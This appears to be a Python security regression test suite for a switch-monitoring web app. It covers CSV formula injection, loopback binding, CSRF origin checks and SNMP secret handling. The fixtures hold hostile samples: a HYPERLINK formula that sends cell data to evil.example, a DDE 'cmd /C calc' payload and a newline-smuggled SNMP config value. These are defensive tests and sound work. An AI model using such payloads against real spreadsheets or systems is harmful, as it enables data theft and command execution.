"""Security regression tests."""
import csv, io, unittest
from store import Store
from web import App, csv_safe

EVIL = '=HYPERLINK("http://evil.example/?x="&A1,"click")'


def seeded_app():
    s = Store(':memory:')
    ifs = {1: dict(name='Gi1/0/1', alias='', speed_mbps=1000, admin=1, oper=1, in_oct=0, out_oct=0, in_err=0, out_err=0)}
    d = lambda i, o: dict(system={'model': 'X', 'ios': '1'}, ifs={1: dict(ifs[1], in_oct=i, out_oct=o)},
                          macs=[('00:11:22:33:44:55', 'Gi1/0/1', 1)], arp={'00:11:22:33:44:55': '10.0.0.5'},
                          nbr={'Gi1/0/1': ('+cmd|\' /C calc\'!A0', 'p', 'CDP')}, hostnames={'00:11:22:33:44:55': EVIL})
    s.ingest('SW', {'host': '1.1.1.1'}, d(0, 0), 1000); s.ingest('SW', {'host': '1.1.1.1'}, d(10, 10), 1060)
    return App(s, [], False), s


class CsvInjection(unittest.TestCase):
    def test_csv_safe_prefixes_formula_starts(self):
        for bad in ('=1+1', '+1', '-1', '@SUM(A1)', '\tx', '\rx'):
            self.assertEqual(csv_safe(bad), "'" + bad)
        self.assertEqual(csv_safe('Gi1/0/1'), 'Gi1/0/1'); self.assertEqual(csv_safe(5), 5)

    def test_export_neutralises_device_names(self):
        app, _ = seeded_app()
        rows = list(csv.reader(io.StringIO(app.csv('SW'))))
        cells = [c for r in rows[1:] for c in r]
        self.assertFalse([c for c in cells if c[:1] in '=+-@'], cells)
        self.assertTrue(any(c.startswith("'" + EVIL) for c in cells))  # name kept, just defused


class Listen(unittest.TestCase):
    def test_default_is_loopback(self):
        from app import resolve_listen
        self.assertEqual(resolve_listen(['demo'])[0], '127.0.0.1')
        self.assertEqual(resolve_listen(['run', 'c.json'], {})[0], '127.0.0.1')

    def test_explicit_flag_required_to_expose(self):
        from app import resolve_listen
        self.assertEqual(resolve_listen(['demo', '--listen', '0.0.0.0']), ('0.0.0.0', ['demo']))
        self.assertEqual(resolve_listen(['--listen', '10.1.1.5', 'run', 'c.json']), ('10.1.1.5', ['run', 'c.json']))

    def test_default_server_binds_loopback_only(self):
        from app import make_server, resolve_listen
        app, _ = seeded_app()
        srv = make_server(resolve_listen(['demo'])[0], 0, app)
        try:
            self.assertEqual(srv.server_address[0], '127.0.0.1')
        finally:
            srv.server_close()


class Csrf(unittest.TestCase):
    def setUp(self):
        import threading
        from app import make_server
        self.app, self.store = seeded_app()
        self.srv = make_server('127.0.0.1', 0, self.app)
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def tearDown(self):
        self.srv.shutdown(); self.srv.server_close()

    def post(self, headers):
        import http.client
        c = http.client.HTTPConnection('127.0.0.1', self.port)
        body = 'sw=SW&port=Gi1%2F0%2F1&label=HACKED'
        c.request('POST', '/rename', body, dict({'Content-Type': 'application/x-www-form-urlencoded'}, **headers))
        r = c.getresponse(); r.read(); return r.status

    def labels(self):
        return self.store.q('SELECT label FROM port_names')

    def test_rejects_missing_and_foreign_origin(self):
        self.assertEqual(self.post({}), 403)
        self.assertEqual(self.post({'Origin': 'http://evil.example'}), 403)
        self.assertEqual(self.post({'Origin': 'null'}), 403)
        self.assertEqual(self.post({'Referer': 'http://evil.example/page'}), 403)
        self.assertEqual(self.labels(), [])

    def test_accepts_same_origin(self):
        host = '127.0.0.1:%d' % self.port
        self.assertEqual(self.post({'Origin': 'http://' + host}), 303)
        self.assertEqual([r[0] for r in self.labels()], ['HACKED'])


class SnmpSecretsOffArgv(unittest.TestCase):
    FAKE = '''#!/usr/bin/env python3
import json, os, stat, sys
conf = os.path.join(os.environ.get('SNMPCONFPATH', ''), 'snmp.conf')
rec = dict(argv=sys.argv[1:], conf=open(conf).read() if os.path.exists(conf) else None,
           mode=stat.S_IMODE(os.stat(conf).st_mode) if os.path.exists(conf) else None)
open(%r, 'w').write(json.dumps(rec))
print('.1.3.6.1.2.1.1.1.0 x')
'''

    def run_fake(self, cfg):
        import json, os, stat, tempfile
        from sources import SnmpSource
        d = tempfile.mkdtemp(); out = os.path.join(d, 'rec.json')
        for tool in ('snmpget', 'snmpbulkwalk'):
            p = os.path.join(d, tool); open(p, 'w').write(self.FAKE % out); os.chmod(p, 0o755)
        old = os.environ['PATH']; os.environ['PATH'] = d + os.pathsep + old
        try:
            SnmpSource(cfg).get('1.3.6.1.2.1.1.1.0')
        finally:
            os.environ['PATH'] = old
        return json.load(open(out))

    def test_v3_passphrases_not_in_argv(self):
        rec = self.run_fake(dict(host='1.2.3.4', version='3', user='noc-ro', auth_pass='AUTHSECRET1', priv_pass='PRIVSECRET2'))
        self.assertNotIn('AUTHSECRET1', ' '.join(rec['argv'])); self.assertNotIn('PRIVSECRET2', ' '.join(rec['argv']))
        self.assertIn('defAuthPassphrase AUTHSECRET1', rec['conf']); self.assertIn('defPrivPassphrase PRIVSECRET2', rec['conf'])
        self.assertEqual(rec['mode'], 0o600)

    def test_v2c_community_not_in_argv(self):
        rec = self.run_fake(dict(host='1.2.3.4', community='COMMSECRET'))
        self.assertNotIn('COMMSECRET', ' '.join(rec['argv'])); self.assertIn('defCommunity COMMSECRET', rec['conf'])

    def test_secret_with_newline_is_refused(self):
        from sources import SnmpSource, DeviceError
        with self.assertRaises(DeviceError):
            SnmpSource(dict(host='h', version='3', user='u', auth_pass='a\ndefCommunity x', priv_pass='p')).get('1.3')


unittest.main() if __name__ == '__main__' else None
